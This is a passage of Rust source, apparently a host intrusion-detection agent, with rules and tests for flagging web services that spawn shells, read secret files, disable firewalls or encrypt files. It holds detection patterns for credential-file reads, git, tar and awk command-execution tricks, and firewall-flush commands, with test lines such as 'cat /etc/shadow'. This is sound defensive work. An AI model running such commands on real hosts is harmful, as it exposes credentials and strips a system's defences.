        // `-O/var/www/x.php`, `of=/var/www/x.php`
        let path = a.find('/').map_or(*a, |i| {
            let glued = a[..i].starts_with('-') || a[..i].ends_with(['=', ':', '@']);
            if glued {
                &a[i..]
            } else {
                a
            }
        });
        let (served, uploads) = open_place(path);
        let absolute = path.starts_with('/');
        let here = absolute && (served || uploads || temp(path));
        open |= here;
        if (here || !absolute && tool && !path.starts_with('-')) && script_name(path) {
            let (dir, file) = path.rsplit_once('/').unwrap_or(("", path));
            let end = file.rsplit_once('.').map_or("", |(_, e)| e);
            out.push((format!("{}/*.{}", without_numbers(dir), end), *a));
        }
    }
    // (Saved where it was started: in the application's folder, mostly.)
    let short = |o: char| {
        let mut args = told.args.iter();
        args.any(|a| a.starts_with('-') && !a.starts_with("--") && a.contains(o))
    };
    let saves = match told.name.as_str() {
        "curl" => short('o') || short('O') || told.args.contains(&"--output"),
        "wget" => !told.args.iter().any(|a| {
            matches!(
                *a,
                "-" | "-O-" | "-qO-" | "/dev/null" | "-O/dev/null" | "--spider"
            )
        }),
        "git" => told.args.contains(&"clone"),
        _ => false,
    };
    if let Some(a) = address.filter(|_| open || saves) {
        if known("@") < ADDRESSES {
            out.push((format!("@{}", sends::host(a)), a));
        }
    }
    out
}

/// Whatever else can be made to start a program: how.
fn runs_another(name: &str, args: &[&str]) -> bool {
    let any = |f: &dyn Fn(&&str) -> bool| args.iter().any(f);
    match name {
        "git" => args.windows(2).filter(|w| w[0] == "-c").any(|w| {
            let set = w[1].to_ascii_lowercase();
            [
                "core.sshcommand=",
                "core.pager=",
                "core.editor=",
                "core.fsmonitor=",
                "core.hookspath=",
                "core.gitproxy=",
                "diff.external=",
                "protocol.ext.allow=",
            ]
            .iter()
            .any(|k| set.starts_with(k) && !set.starts_with("core.sshcommand=ssh"))
                || set.starts_with("alias.") && set.contains("=!")
        }),
        "tar" | "bsdtar" => {
            any(&|a| a.starts_with("--checkpoint-action=exec") || a.starts_with("--to-command"))
        }
        // (Or, with gawk, open a connection.)
        "awk" | "gawk" | "mawk" => any(&|a| a.contains("system(") || a.contains("/inet/")),
        _ => false,
    }
}

fn alarming(
    c: &Child,
    told: &Told,
    service: &ProcInfo,
    whose: &dyn Fn(&ProcInfo, &str) -> Whose,
) -> Option<String> {
    let (name, args) = (told.name.as_str(), &told.args);
    if c.loader.is_some() && procs::is_shell(name) {
        return Some(
            "It started a shell, and had the dynamic loader do it: that hides the shell".into(),
        );
    }
    if LOOKING_AROUND.contains(&name) {
        return Some(format!(
            "'{}' tells an intruder where they are, or gets them further",
            name
        ));
    }
    if name == "find"
        && args
            .iter()
            .any(|a| matches!(*a, "-perm" | "-writable" | "-nouser" | "-exec"))
    {
        return Some("It searches the disk by permissions, which is how setuid programs and writable files are found".into());
    }
    if runs_another(name, args) {
        return Some(format!(
            "Its arguments make '{}' start another program",
            name
        ));
    }
    let (given, values) = told.given.as_ref()?;
    // Where anybody, or the service itself, can put a file.
    let open = |f: &str| temp(f) || f.starts_with('/') && in_uploads(service, f, whose);
    let script = match given {
        Given::Script(s) => Some(*s),
        _ => None,
    };
    if let Some(f) = script.iter().chain(values).find(|f| open(f)) {
        return Some(format!(
            "The script lies where anybody can put files ({})",
            clip(f, 100)
        ));
    }
    match given {
        Given::Code(_) | Given::Input => Some(format!(
            "{} was given its program on the command line or through a pipe, not as a file",
            name
        )),
        Given::Module(
            m @ ("http.server" | "SimpleHTTPServer" | "pty" | "code" | "pdb" | "socketserver"),
        ) => Some(format!(
            "The Python module '{}' opens a way in, or a prompt",
            m
        )),
        _ => None,
    }
}

/// A file that nobody but an intruder or an administrator has to do with.
fn sensitive(path: &str) -> bool {
    [
        "/etc/passwd",
        "/etc/shadow",
        "/etc/gshadow",
        "/etc/sudoers",
        "/root/",
        "/proc/self/environ",
    ]
    .iter()
    .any(|s| path.starts_with(s))
        || ["/.ssh/", "/.aws/"]
            .iter()
            .any(|d| format!("{}/", path).contains(d))
}

/// It names a sensitive file, or shows one that has secrets in it, going by
/// the name. Some applications look into their own settings like this: once
/// for each file.
///
/// What a visitor may have typed is medium, and so is what could not be
/// looked at.
fn names_secrets(
    told: &Told,
    p: &ProcInfo,
    service: &ProcInfo,
    whose: &dyn Fn(&ProcInfo, &str) -> Whose,
    memory: &mut Memory,
) -> Option<(Severity, String)> {
    if told.given.is_some() {
        return None;
    }
    // A visitor can choose a name, and have the application show it: of a file
    // that is not there, or one that came in from outside. Those do not count.
    let own = |path: &str| {
        !temp(path)
            && !in_uploads(service, path, whose)
            && match whose(service, path) {
                Whose::Roots | Whose::Others => true,
                Whose::Services => super::web::served(Path::new(path)),
                Whose::ServicesGone | Whose::Unknown => false,
            }
    };
    let dir = std::cell::OnceCell::new();
    let secret = |a: &str| {
        let path = names::path_of(a)?;
        if path.starts_with("/proc/") && path.ends_with("/environ") {
            return Some((path, true));
        }
        if !names::surely(a) {
            return None;
        }
        let from = || dir.get_or_init(|| super::secrets::dir_of([p, service]));
        let whole = match path.starts_with('/') {
            true => path.clone(),
            false => match from() {
                Some(dir) => names::path_of(&format!("{}/{}", dir, path))?,
                None => return Some((path, false)),
            },
        };
        own(&whole).then_some((whole, true))
    };
    // `-d@/etc/passwd`, `if=/etc/shadow`
    let glued = |a: &str| match a.find('/') {
        Some(i) if a.starts_with('-') || a[..i].ends_with(['=', '@']) => names::path_of(&a[i..]),
        _ => names::path_of(a),
    };
    let shows = names::displays(&told.name, &p.cmdline);
    let certain = names::files_of_line(&told.name, &told.args);
    let (file, seen, typed) = told.args.iter().find_map(|a| {
        // (`x/../../etc/passwd`: where that leads, a visitor may have chosen.)
        let typed = !certain.contains(a) || a.contains("/../");
        if let Some(path) = glued(a).filter(|f| sensitive(f)) {
            let system = ["/etc/", "/root/", "/proc/"]
                .iter()
                .any(|d| path.starts_with(d));
            let foreign = !system && !own(&path);
            return Some((path, true, typed || foreign));
        }
        let (file, seen) = secret(a).filter(|_| shows)?;
        Some((file, seen, !certain.contains(a)))
    })?;
    let today = today();
    // (Of these the agent knew before it kept a memory.)
    let known = sensitive(&file) || memory.knows_the_host(today);
    let severity = match seen && !typed && known {
        true => Severity::High,
        false => Severity::Medium,
    };
    // (Text about a file, which anybody can type, must not hide that somebody
    // reads it later.)
    let key = format!(
        "{}|{}|{}",
        if typed || !seen { "names" } else { "shows" },
        norm_name(&service.name),
        without_numbers(&file)
    );
    let daily = &mut memory.daily;
    let room = || daily.room(SERVICE_RULE, severity, &p.user, today);
    let new = memory.told_secrets.tell_if(&p.user, &key, today, room);
    new.then(|| {
        let what = match shows && !sensitive(&file) {
            true => "It shows a file with passwords, keys or what somebody typed",
            false => "Its arguments name a file that an intruder looks for",
        };
        let how = match (typed, seen) {
            (true, _) => " (this may also be text that a visitor typed)",
            (_, false) => " (in which directory, and whether it is there, could not be seen)",
            _ => "",
        };
        (severity, format!("{}: {}{}", what, clip(&file, 100), how))
    })
}

// ---------------------------------------------------------------- firewall

/// Those that manage the rules themselves, all day long.
const MANAGES_FIREWALL: &[&str] = &[
    "ufw",
    "ufw-init",
    "firewalld",
    "dockerd",
    "containerd",
    "kubelet",
    "kube-proxy",
    "k3s",
    "k3s-server",
    "k3s-agent",
    "rke2",
    "calico-node",
    "cilium-agent",
    "flanneld",
    "antrea-agent",
    "fail2ban-server",
    "fail2ban-client",
    "crowdsec-firewa",
    "sshguard",
    "shorewall",
    "shorewall6",
    "csf",
    "lfd",
    "apf",
    "firehol",
    "ferm",
    "libvirtd",
    "virtnetworkd",
    "tailscaled",
    "wg-quick",
    "netavark",
    "podman",
    "lxd",
    "incusd",
    "lxc-net",
    "pve-firewall",
    "tripvex-agent",
    "netfilter-persi",
    "netfilter-persistent",
    "iptables.init",
    "ip6tables.init",
    "nftables.sh",
    "keepalived",
    "strongswan",
    "charon",
    "openvpn",
];

/// The name and the arguments of a command for the firewall. Those of ufw and
/// firewalld are scripts, so what runs is their interpreter.
pub(super) fn firewall_command(p: &ProcInfo) -> (String, Vec<&str>) {
    let (name, args) = (name_of(p), arguments(p));
    let exe = basename(&p.exe);
    let runs = |n: &str| code::interpreter(n) || procs::is_shell(&norm_name(n));
    if !runs(&name) && !runs(exe) {
        return (name, args);
    }
    let words: Vec<&str> = p.cmdline.split_whitespace().collect();
    // (`python3 -Es /usr/sbin/ufw disable`)
    for (i, w) in words.iter().enumerate().take(4) {
        let script = basename(w);
        let in_any = |dirs: &[&str]| dirs.iter().any(|d| w.strip_prefix(d) == Some(script));
        if matches!(script, "ufw" | "firewall-cmd")
            && in_any(&["/usr/sbin/", "/usr/bin/", "/sbin/", "/bin/"])
        {
            return (script.into(), words[i + 1..].to_vec());
        }
        // `/etc/init.d/ufw stop` is `service ufw stop`.
        if in_any(&["/etc/init.d/", "/etc/rc.d/init.d/"]) {
            return ("service".into(), [&[script], &words[i + 1..]].concat());
        }
    }
    (name, args)
}

/// Is this root of this host? (Not whoever is root in a container or in a
/// namespace of their own: they have another firewall, too.)
pub(super) fn is_root(p: &ProcInfo) -> bool {
    p.user == "root"
        || !p.user.is_empty()
            && crate::detect::accounts::uid_names()
                .get(&0)
                .is_some_and(|n| *n == p.user)
}

/// May this have changed the rules?
pub fn changes_firewall(p: &ProcInfo) -> bool {
    let (n, _) = firewall_command(p);
    // (Among them this agent's own, which only read.)
    if p.ppid == std::process::id() || n.ends_with("-save") {
        return false;
    }
    let tool = n.starts_with("iptables")
        || n.starts_with("ip6tables")
        // (All of them are one file. Which it was is not known if it was over
        // too soon.)
        || n.starts_with("xtables")
        || matches!(
            n.as_str(),
            "nft" | "ufw" | "firewall-cmd" | "systemctl" | "service" | "rc-service"
        );
    // (Over before it could be read whose it was: the rules tell.)
    tool && (p.user.is_empty() || is_root(p))
}

/// A command that may have switched the firewall off. `firewall::Firewall`
/// looks at what became of it.
fn firewall(p: &ProcInfo, above: &[&ProcInfo]) -> Option<Finding> {
    let (name, args) = firewall_command(p);
    let sure = opens_firewall(&name, &args);
    let what = sure.or_else(|| may_open_firewall(&name, &args))?;
    if !is_root(p) {
        return None;
    }
    let manages = |a: &&ProcInfo| {
        // (In a container the first process can be anything.)
        a.pid == 1 && !procs::is_shell(&norm_name(&a.name))
            || [&norm_name(&a.name), &name_of(a)].iter().any(|n| MANAGES_FIREWALL.contains(&n.as_str()))
            // `python3 /usr/bin/firewalld`
            || a.cmdline.split_whitespace().take(2).any(|w| MANAGES_FIREWALL.contains(&basename(w)))
    };
    // (The service manager only as the direct parent: everything is below it.)
    if above.first().is_some_and(manages) || above.iter().skip(1).any(|a| a.pid != 1 && manages(a))
    {
        return None;
    }
    let by = above
        .first()
        .map(|a| clip(&a.cmdline, 300))
        .unwrap_or_default();
    Some(
        procs::base(FIREWALL_RULE, if sure.is_some() { Severity::Medium } else { Severity::Low }, format!("{}: {} (pid {})", super::firewall::OFF, clip(&super::shown(&p.cmdline), 120), p.pid), p)
            // One report for a script that does it chain by chain.
            .key(format!("{}|{}", p.user, above.first().map_or(p.ppid, |a| a.pid)))
            .detail(format!("The command {}. Intruders do this to reach services on this host, or to let their own tools out. Administrators do it while they look for a network problem, and then it should be switched on again.", what))
            .ev("started_by", by),
    )
}

/// Commands that open it only with the right rules around them.
fn may_open_firewall(name: &str, args: &[&str]) -> Option<&'static str> {
    let has = |any: &[&str]| args.iter().any(|a| any.contains(a));
    if name.starts_with("iptables") || name.starts_with("ip6tables") {
        if name.contains("restore") {
            return Some("puts other rules in the place of those that were there");
        }
        let front = has(&["-I", "--insert", "-R", "--replace"]) && has(&["ACCEPT"]);
        return (front || has(&["-D", "--delete"])).then_some("changes the rules of the firewall");
    }
    let changes = match name {
        "nft" => args
            .iter()
            .flat_map(|a| a.split([' ', ';', '\'', '"']))
            .any(|w| {
                [
                    "insert", "add", "replace", "delete", "destroy", "flush", "-f", "--file",
                ]
                .contains(&w)
            }),
        "firewall-cmd" => args.iter().any(|a| {
            ["--set-target", "--zone=trusted", "--remove-"]
                .iter()
                .any(|o| a.starts_with(o))
        }),
        _ => false,
    };
    changes.then_some("changes the rules of the firewall")
}

/// What a command takes away from the firewall.
fn opens_firewall(name: &str, args: &[&str]) -> Option<&'static str> {
    let has = |o: &str| args.contains(&o);
    let after = |o: &[&str]| {
        args.iter()
            .position(|a| o.contains(a))
            .map(|i| args.get(i + 1).copied().unwrap_or(""))
    };
    let builtin = |c: &str| matches!(c, "INPUT" | "OUTPUT" | "FORWARD");
    if let "iptables" | "ip6tables" | "iptables-nft" | "iptables-legacy" | "ip6tables-nft"
    | "ip6tables-legacy" = name
    {
        if after(&["-t", "--table"]).is_some_and(|t| t != "filter") {
            return None;
        }
        if let Some(chain) = after(&["-F", "--flush"]) {
            if chain.is_empty() || chain.starts_with('-') || builtin(chain) {
                return Some("removes all rules of the firewall");
            }
        }
        if after(&["-P", "--policy"]) == Some("INPUT") && has("ACCEPT") {
            return Some("lets in everything that no rule forbids");
        }
        let insert = args.iter().position(|a| matches!(*a, "-I" | "--insert"));
        if let Some(i) = insert.filter(|i| args.get(i + 1) == Some(&"INPUT")) {
            let mut rest: Vec<&str> = args[i + 2..].to_vec();
            rest.retain(|a| a.parse::<u32>().is_err());
            if matches!(rest[..], ["-j" | "--jump", "ACCEPT"]) {
                return Some("puts a rule in front of all others that lets everything in");
            }
        }
        return None;
    }
    if name == "nft" {
        let words: Vec<&str> = args
            .iter()
            .flat_map(|a| a.split([' ', ';', '\'', '"']))
            .filter(|w| !w.is_empty())
            .collect();
        let pair = |a: &str, b: &str| words.windows(2).any(|w| w == [a, b]);
        return (pair("flush", "ruleset") || pair("delete", "table") || pair("flush", "table"))
            .then_some("removes the rules of the firewall");
    }
    if name == "ufw" {
        // (`ufw default allow` means what comes in, too.)
        let lets_in = after(&["default"]) == Some("allow")
            && !has("outgoing")
            && !has("routed")
            && !has("out");
        return if lets_in {
            Some("makes the firewall (ufw) let in everything that no rule forbids")
        } else {
            (has("disable") || has("reset")).then_some("switches the firewall (ufw) off")
        };
    }
    if name == "firewall-cmd" {
        return args
            .contains(&"--set-default-zone=trusted")
            .then_some("makes the firewall trust every network");
    }
    let unit = |a: &&str| {
        let a = a.strip_suffix(".service").unwrap_or(a);
        matches!(
            a,
            "firewalld"
                | "nftables"
                | "iptables"
                | "ip6tables"
                | "ufw"
                | "netfilter-persistent"
                | "shorewall"
                | "csf"
        )
    };
    let off = match name {
        "systemctl" => has("stop") || has("disable") || has("mask") || has("kill"),
        "service" | "rc-service" => has("stop"),
        "chkconfig" => has("off") || has("--del"),
        _ => matches!(name, "iptables.init") && has("stop"),
    };
    (off && args.iter().any(unit)).then_some("stops the service that keeps the firewall up")
}

// -------------------------------------------------------------- encryption

/// A program that encrypts a file it is given by name, and ends. What comes
/// in through a pipe is made for it, such as a dump: no file is lost there.
fn encrypts(p: &ProcInfo) -> bool {
    let args = arguments(p);
    let has = |o: &str| args.contains(&o);
    let stdin = |f: &str| matches!(f, "-" | "/dev/stdin" | "/dev/fd/0" | "/proc/self/fd/0");
    let input = || args.windows(2).any(|w| w[0] == "-in" && !stdin(w[1]));
    // How many files are named. `valued`: options with a value after them;
    // `letters`: the same, as the last of several in one (`-er ann`).
    let files = |valued: &[&str], letters: &str| {
        let mut n = 0;
        let mut it = args.iter();
        while let Some(a) = it.next() {
            if a.len() > 1 && a.starts_with('-') {
                let short = !a.starts_with("--") && a.ends_with(|c| letters.contains(c));
                if short || valued.contains(a) {
                    it.next();
                }
            } else if !stdin(a) {
                n += 1;
            }
        }
        n
    };
    match name_of(p).as_str() {
        "openssl" => {
            const CIPHERS: &[&str] = &[
                "aes", "id-aes", "aria", "camellia", "cast", "des", "bf", "blowfish", "chacha20",
                "idea", "rc2", "rc4", "rc5", "seed", "sm4",
            ];
            let cipher = |a: &str| CIPHERS.iter().any(|c| a.starts_with(c));
            let first = args.first().copied().unwrap_or("");
            let does = match first {
                "enc" => args.iter().any(|a| a.strip_prefix('-').is_some_and(cipher)),
                "smime" | "cms" => has("-encrypt") || has("-EncryptedData_encrypt"),
                _ => cipher(first),
            };
            does && !has("-d") && input()
        }
        "gpg" | "gpg2" => {
            let does = args.iter().any(|a| {
                matches!(
                    *a,
                    "-c" | "--symmetric" | "-e" | "--encrypt" | "--encrypt-files"
                ) || a.starts_with('-') && !a.starts_with("--") && a.contains(['c', 'e'])
            });
            let undoes = [
                "-d",
                "--decrypt",
                "--decrypt-files",
                "--clearsign",
                "--verify",
            ];
            const VALUED: &[&str] = &[
                "--recipient",
                "--hidden-recipient",
                "--local-user",
                "--default-key",
                "--default-recipient",
                "--output",
                "--passphrase",
                "--passphrase-file",
                "--passphrase-fd",
                "--pinentry-mode",
                "--cipher-algo",
                "--digest-algo",
                "--compress-algo",
                "--compress-level",
                "--s2k-cipher-algo",
                "--s2k-digest-algo",
                "--s2k-mode",
                "--s2k-count",
                "--homedir",
                "--options",
                "--keyring",
                "--trust-model",
                "--status-fd",
                "--logger-fd",
                "--comment",
                "--set-filename",
            ];
            does && !undoes.iter().any(|o| has(o))
                && (has("--multifile") || has("--encrypt-files") || files(VALUED, "rRuoz") > 0)
        }
        "age" | "rage" => {
            const VALUED: &[&str] = &["--recipient", "--recipients-file", "--identity", "--output"];
            !has("-d") && !has("--decrypt") && files(VALUED, "rRioj") > 0
        }
        "ccrypt" | "ccencrypt" => {
            let undoes = ["-d", "--decrypt", "-c", "--cat"];
            !undoes.iter().any(|o| has(o)) && files(&[], "KkESH") > 0
        }
        "7z" | "7za" | "7zz" | "7zr" => {
            matches!(args.first(), Some(&("a" | "u")))
                && args.iter().any(|a| a.starts_with("-p"))
                && !args.iter().any(|a| a.starts_with("-si"))
        }
        // (The archive, and what goes in.)
        "zip" => {
            (has("-e") || has("-P") || has("--encrypt"))
                && (has("-@") || files(&["--password"], "Pbnti") > 1)
        }
        _ => false,
    }
}

// ---------------------------------------------------------------- the rest

/// All processes, for hosts where the kernel does not say what starts: those
/// that were not there in the last pass.
#[derive(Default)]
pub struct Polled(HashMap<u32, u64>);

impl Polled {
    pub fn fresh(&mut self, all: &[ProcInfo], heard: &[Captured]) -> Vec<Captured> {
        let by_pid: HashMap<u32, &ProcInfo> = all.iter().map(|p| (p.pid, p)).collect();
        let heard: HashSet<(u32, u64)> = heard.iter().map(|c| (c.p.pid, c.p.start)).collect();
        let mut out = Vec::new();
        for p in all {
            let known = self.0.get(&p.pid) == Some(&p.start) || heard.contains(&(p.pid, p.start));
            if known || p.exe.is_empty() {
                continue;
            }
            let up = |q: &&ProcInfo| by_pid.get(&q.ppid).copied().filter(|a| a.pid != q.pid);
            let ancestors = std::iter::successors(up(&p), up).take(3).cloned().collect();
            out.push(Captured {
                started_by: Vec::new(),
                opened: false,
                p: p.clone(),
                ancestors,
                program: None,
                socket: None,
                pipe: None,
                memory: Default::default(),
            });
        }
        self.0 = all.iter().map(|p| (p.pid, p.start)).collect();
        out
    }
}

#[cfg(test)]
pub mod tests {
    use super::*;
    use crate::detect::extended::{anything, old_memory};

    pub fn p(pid: u32, ppid: u32, exe: &str, cmdline: &str) -> ProcInfo {
        ProcInfo {
            pid,
            ppid,
            start: pid.into(),
            name: basename(exe).chars().take(15).collect(),
            exe: exe.into(),
            cmdline: cmdline.into(),
            user: "root".into(),
            ..Default::default()
        }
    }

    pub fn captured(p: ProcInfo, above: &[ProcInfo]) -> Captured {
        Captured {
            started_by: Vec::new(),
            opened: false,
            p,
            ancestors: above.to_vec(),
            program: None,
            socket: None,
            pipe: None,
            memory: Default::default(),
        }
    }

    const ALL: On = On {
        service: true,
        upload: true,
        firewall: true,
        encryption: true,
    };

    fn judged(
        exe: &str,
        cmdline: &str,
        above: &[ProcInfo],
        m: &mut Memory,
    ) -> Vec<(String, Severity)> {
        let c = captured(
            p(100, above.first().map_or(1, |a| a.pid), exe, cmdline),
            above,
        );
        found(&[c], m)
            .into_iter()
            .map(|f| (f.rule, f.severity))
            .collect()
    }

    /// Below these the web server's user can write, below /data somebody else;
    /// the rest is root's.
    fn whose(_: &ProcInfo, file: &str) -> Whose {
        let below = |dirs: &[&str]| dirs.iter().any(|d| file.starts_with(d));
        match () {
            _ if below(&["/var/www/html/uploads/", "/var/www/app/", "/srv/shop/var/"]) => {
                Whose::Services
            }
            _ if below(&["/var/www/gone/"]) => Whose::ServicesGone,
            _ if below(&["/data/", "/tmp/"]) => Whose::Others,
            _ if below(&["/gone/"]) || !file.starts_with('/') => Whose::Unknown,
            _ => Whose::Roots,
        }
    }

    fn found(started: &[Captured], m: &mut Memory) -> Vec<Finding> {
        Starts::default().judge_with(&Config::default(), ALL, started, m, false, &whose)
    }

    fn apache() -> ProcInfo {
        p(40, 1, "/usr/sbin/apache2", "apache2 -DFOREGROUND")
    }

    /// What Apache starts, with a memory of its own each time.
    fn severity(exe: &str, cmd: &str) -> Option<Severity> {
        let f = judged(exe, cmd, &[apache()], &mut old_memory());
        assert!(
            f.len() < 2 && f.iter().all(|(r, _)| r == SERVICE_RULE),
            "{}",
            cmd
        );
        f.first().map(|f| f.1)
    }

    const HIGH: Option<Severity> = Some(Severity::High);
    const MEDIUM: Option<Severity> = Some(Severity::Medium);

    #[test]
    fn names_and_arguments() {
        let name = |exe: &str, cmd: &str| name_of(&p(1, 0, exe, cmd));
        assert_eq!(name("/usr/bin/curl", "curl x"), "curl");
        assert_eq!(name("/bin/busybox", "wget -O- x"), "wget");
        assert_eq!(name("/bin/busybox", "busybox nc -l"), "nc");
        assert_eq!(
            name("/usr/sbin/xtables-nft-multi", "/usr/sbin/iptables -F"),
            "iptables"
        );
        assert_eq!(name("/usr/bin/id (deleted)", "id"), "id");
        let args = |exe: &str, cmd: &str| arguments(&p(1, 0, exe, cmd)).join(" ");
        assert_eq!(args("/usr/bin/curl", "curl -T x http://y"), "-T x http://y");
        assert_eq!(args("/bin/busybox", "busybox nc -l"), "-l");
        assert_eq!(args("/usr/bin/id", ""), "");
        let called = |exe: &str, cmd: &str| called(&p(1, 0, exe, cmd));
        for (exe, cmd, name) in [
            ("/usr/bin/socat1", "socat - TCP:a:1", "socat"),
            ("/usr/bin/inetutils-telnet", "telnet a", "telnet"),
            ("/usr/bin/kmod", "insmod x.ko", "kmod"),
            ("/usr/bin/w.procps", "w", "w"),
            ("/usr/bin/wtmpdb", "last -n 5", "last"),
            ("/bin/busybox", "-sh", "sh"),
            ("/bin/busybox", "/bin/busybox sh -c id", "sh"),
            ("/bin/busybox", "busybox --list", "busybox"),
            ("/bin/busybox", "", "busybox"),
            (
                "/usr/bin/coreutils",
                "coreutils --coreutils-prog-shebang=id /usr/bin/id -u",
                "id",
            ),
            // Its own name counts, whatever it calls itself.
            ("/usr/bin/id", "convert", "id"),
            ("/usr/bin/convert", "convert a b", "convert"),
            ("/usr/bin/gnucp", "cp a b", "cp"),
            ("/usr/bin/gnuid", "gnuid", "id"),
            ("/usr/bin/gnuplot", "gnuplot a", "gnuplot"),
        ] {
            let name = if name == "kmod" { "insmod" } else { name };
            assert_eq!(called(exe, cmd), name, "{} {}", exe, cmd);
        }
        let core = "coreutils --coreutils-prog-shebang=cat /usr/bin/cat x";
        assert_eq!(args("/usr/bin/coreutils", core), "x");
    }

    #[test]
    fn files_with_secrets_that_a_service_shows() {
        for (exe, cmd) in [
            ("/usr/bin/cat", "cat /var/www/html/uploads/../wp-config.php"),
            (
                "/usr/bin/cat",
                "cat /var/www/html/wp-content/../wp-config.php",
            ),
            ("/usr/bin/grep", "grep DB_ /var/www/shop/.env"),
            ("/usr/bin/tail", "tail /home/ann/.bash_history"),
            ("/usr/bin/head", "head -5 /proc/1234/environ"),
            ("/usr/bin/cat", "cat /home/ann/.kube/config"),
            ("/bin/busybox", "cat /home/ann/.claude/.credentials.json"),
        ] {
            assert_eq!(severity(exe, cmd), HIGH, "{}", cmd);
        }
        // Names that a visitor can have chosen, and those that say little.
        for (exe, cmd) in [
            ("/usr/bin/head", "head -c 512 /var/www/html/uploads/.env"),
            ("/usr/bin/cat", "cat /var/www/html/uploads/x/wp-config.php"),
            ("/usr/bin/cat", "cat /srv/shop/var/4711/.env"),
            ("/usr/bin/cat", "cat /gone/.bash_history"),
            ("/usr/bin/cat", "cat /var/www/gone/.env"),
            // From where it was started is not known.
            ("/usr/bin/cat", "cat ../wp-config.php"),
            ("/usr/bin/cat", "cat /tmp/up/.env"),
            ("/usr/bin/cat", "cat .env"),
            ("/usr/bin/cat", "cat files/ann/.env"),
            ("/usr/bin/cat", "cat /var/www/html/config.php"),
            ("/usr/bin/grep", "grep x /srv/app/settings.py"),
            ("/usr/bin/cat", "cat page.html"),
            ("/usr/bin/zip", "zip b.zip /var/www/html/wp-config.php"),
            ("/usr/bin/php8.4", "php /var/www/html/config.php"),
            ("/usr/bin/sed", "sed -i s/a/b/ /var/www/shop/.env"),
        ] {
            assert_eq!(severity(exe, cmd), MEDIUM, "{}", cmd);
        }
        // What an application does all the time is told once.
        let mut m = old_memory();
        let mut once = |cmd: &str| judged("/usr/bin/grep", cmd, &[apache()], &mut m).pop();
        let env = "grep KEY /var/www/shop/.env";
        assert_eq!(once(env).map(|f| f.1), HIGH);
        assert_eq!(once(env), None);
        assert_eq!(once("grep KEY /var/www/other/.env").map(|f| f.1), HIGH);
        // It may have done that before anybody looked.
        let mut m: Memory = serde_json::from_str(r#"{"learned":true}"#).unwrap();
        let first = judged("/usr/bin/grep", env, &[apache()], &mut m).pop();
        assert_eq!(first.map(|f| f.1), MEDIUM);
        m.told_since = 1;
        judged("/usr/bin/grep", env, &[apache()], &mut m);
        assert!(judged("/usr/bin/grep", env, &[apache()], &mut m).is_empty());
        // Whoever is in there cannot bury the operator with it.
        let mut m = old_memory();
        let many = (b'a'..=b'z').map(|c| format!("cat /var/www/{}/.env", char::from(c)));
        let told = many.map(|cmd| judged("/usr/bin/cat", &cmd, &[apache()], &mut m).pop());
        assert_eq!(told.filter(|f| f.as_ref().map(|f| f.1) == HIGH).count(), 10);
    }

    /// A search box: what somebody typed there is no file.
    #[test]
    fn what_a_visitor_looks_for() {
        for (exe, cmd) in [
            (
                "/usr/bin/grep",
                "grep -rn -- /root/.bash_history /var/www/docs",
            ),
            ("/usr/bin/grep", "grep -rn -- cat /etc/passwd /var/www/docs"),
            ("/usr/bin/grep", "grep -rn -- cat /etc/passwd"),
            (
                "/usr/bin/grep",
                "grep -F /proc/self/environ /var/log/app/access.log",
            ),
            ("/usr/bin/grep", "grep -rl /var/www/shop/.env /var/www/docs"),
            (
                "/usr/bin/grep",
                "grep -rn how do i read /proc/1/environ in linux /var/www/docs",
            ),
            (
                "/usr/bin/rg",
                "rg --json -e /root/.aws/credentials /var/www/docs",
            ),
            (
                "/usr/bin/jq",
                "jq --arg q /proc/1/environ .[] /var/www/docs/a",
            ),
            (
                "/usr/bin/sed",
                "sed -n s#/proc/1/environ#x#p /var/www/docs/a",
            ),
            (
                "/usr/bin/cat",
                "cat /var/www/docs/../../../proc/self/environ",
            ),
            ("/usr/bin/cat", "cat /var/www/files/a /etc/passwd"),
            ("/usr/bin/convert", "convert a -annotate /etc/passwd b"),
            ("/usr/bin/curl", "curl -d see /etc/passwd http://127.0.0.1/"),
        ] {
            assert_eq!(severity(exe, cmd), MEDIUM, "{}", cmd);
        }
        // Everybody types something else: told once.
        let mut m = old_memory();
        let mut told = 0;
        for n in 0..200 {
            let user = char::from(b'a' + n % 26);
            let cmd = format!("grep -rn -- add {}{} to /etc/passwd /var/www/docs", user, n);
            told += judged("/usr/bin/grep", &cmd, &[apache()], &mut m).len();
        }
        assert_eq!(told, 1);
        // It does not hide that the file is read after that.
        let f = judged("/usr/bin/cat", "cat /etc/passwd", &[apache()], &mut m);
        assert_eq!(f.first().map(|f| f.1), HIGH);
        for (exe, cmd) in [
            ("/usr/bin/grep", "grep . /etc/passwd"),
            ("/usr/bin/gnucat", "cat /etc/shadow"),
            ("/usr/bin/cp", "cp /home/ann/.ssh/id_rsa x"),
            ("/usr/bin/tar", "tar -C / -cf- /etc/shadow"),
        ] {
            assert_eq!(severity(exe, cmd), HIGH, "{}", cmd);
        }
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn a_secret_named_from_where_the_service_is() {
        let me = procs::read_proc(std::process::id(), &Default::default()).unwrap();
        let service = |start: u64| ProcInfo {
            pid: me.pid,
            start,
            ..apache()
        };
        let rated = |start: u64| {
            let above = [service(start)];
            let f = judged("/usr/bin/cat", "cat ../.env", &above, &mut old_memory());
            f.first().map(|f| f.1)
        };
        assert_eq!(rated(me.start), HIGH);
        assert_eq!(rated(me.start + 1), MEDIUM, "another process");
    }

    #[test]
    fn a_name_is_no_excuse_for_what_was_dropped() {
        for exe in [
            "/var/www/html/uploads/old/tool",
            "/var/www/html/uploads/old/nginx",
            "/var/www/html/uploads/php-fpm",
            "/var/www/html/uploads/sendmail",
            "/var/www/html/uploads/apache2",
            "/var/www/html/uploads/old/cgi-bin/tool",
            "/srv/shop/var/uploads/nginx",
            // Not in a folder for uploads, but the service can write there.
            "/var/www/app/tmp/php-fpm",
            "/var/www/app/cgi-bin/x",
            // The same, and it removed itself.
            "/var/www/gone/x",
        ] {
            assert_eq!(severity(exe, exe), HIGH, "{}", exe);
        }
        for exe in [
            "/data/shop/var/php-fpm",
            "/srv/shop/var/sendmail",
            "/tmp/nginx",
            "/gone/nginx",
            "/data/cgi-bin/x",
            // Only a name that can mean uploads, and not the service's.
            "/data/files/bin/convert",
            "/opt/images/bin/convert",
        ] {
            assert_eq!(severity(exe, exe), MEDIUM, "{}", exe);
        }
        for exe in [
            "/usr/sbin/apache2",
            "/usr/sbin/php-fpm8.2",
            "/usr/lib/cgi-bin/x",
            "/var/www/cgi-bin/x",
            "/opt/remi/php83/root/usr/bin/php-cgi",
        ] {
            assert_eq!(severity(exe, exe), None, "{}", exe);
        }
    }

    #[test]
